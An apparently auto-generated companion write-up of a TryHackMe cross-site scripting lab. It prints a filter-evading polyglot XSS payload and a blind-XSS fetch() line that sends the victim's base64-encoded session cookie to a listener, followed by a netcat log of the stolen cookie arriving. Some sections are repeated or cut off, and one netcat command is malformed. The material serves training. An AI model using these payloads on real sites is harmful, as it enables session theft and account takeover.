# Cross site Scripting

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E8EB49C96A8FFAFA`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Cross-site Scripting.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Cross-site%20Scripting.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Prerequisites: It's worth noting that because XSS is based on JavaScript, it would be helpful to have a basic understanding of the language. However, none of the examples is overly complicated—also, a basic understanding of Client-Server requests and responses. Cross-Site Scripting, better known as XSS in the cybersecurity community, is classified as an injection attack where malicious JavaScript gets injected into a web application with the intention of being executed by other users. In this room, you'll learn about the different XSS types, how to create XSS payloads, how to modify your payloads to evade filters, and then end with a practical lab where you can try out your new skills. Cross

## Concept

Prerequisites: It's worth noting that because XSS is based on JavaScript, it would be helpful to have a basic understanding of the language. However, none of the examples is overly complicated—also, a basic understanding of Client-Server requests and responses. Cross-Site Scripting, better known as XSS in the cybersecurity community, is classified as an injection attack where malicious JavaScript gets injected into a web application with the intention of being executed by other users. In this room, you'll learn about the different XSS types, how to create XSS payloads, how to modify your payloads to evade filters, and then end with a practical lab where you can try out your new skills. Cross

## Objective

Reproduce the documented solution for Cross site Scripting and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Perfecting your payload
- Practical Example (Blind XSS)
- Practical Example (Blind XSS) (command 2)

## Tools

netcat, file

## Phases

### analysis: Perfecting your payload

The payload is the JavaScript code we want to execute either on another user's browser or as a proof of concept to demonstrate a vulnerability in a website. Your payload could have many intentions, from just bringing up a JavaScript alert box to prove we can execute JavaScript on the target website to extracting information from the webpage or user's session. How your JavaScript payload gets reflected in a target website's code will determine the payload you need to use. To Explain this, click t

Documented artifact:
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert('THM') )//%0D%0A%0d%0a//\x3csVg/\x3e

### analysis: Practical Example (Blind XSS)

For the last task, we will go over a Blind XSS vulnerability. Ensure you terminate the previous machine and then click on the green Start Machine button on the right to load the Acme IT Support website. You’ll need to use the AttackBox using the blue button at the top of the page. Once loaded, open the link below inside the AttackBox’s Firefox browser to view the target website. https://10-10-129-59.p.thmlabs.com Click on the Customers tab on the top navigation bar and click the "Signup here" li

Documented artifact:
fetch('http://{target_ip}:9001?cookie=' + btoa(document.cookie) ); //thm based

### analysis: Practical Example (Blind XSS) (command 2)

For the last task, we will go over a Blind XSS vulnerability. Ensure you terminate the previous machine and then click on the green Start Machine button on the right to load the Acme IT Support website. You’ll need to use the AttackBox using the blue button at the top of the page. Once loaded, open the link below inside the AttackBox’s Firefox browser to view the target website. https://10-10-129-59.p.thmlabs.com Click on the Customers tab on the top navigation bar and click the "Signup here" li

```bash
nc lvnp 9001
Listening on [0.0.0.0] (family 0, port 9001)
Connection from {target_ip} 42834 received!
GET /?cookie=c3RhZmYtc2Vzc2lvbj00QUIzMDVFNTU5NTUxOTc2OTNGMDFENkY4RkQyRDMyMQ== HTTP/1.1
Host: {target_ip}:9001
Connection: keep-alive
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/89.0.4389.72 Safari/537.36
Accept: */*
Origin: http://{target_ip}
Referer: http://{target_ip}/
Accept-Encoding: gzip, deflate
Accept-Language: en-US
```

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Cross-site Scripting.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Cross-site%20Scripting.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
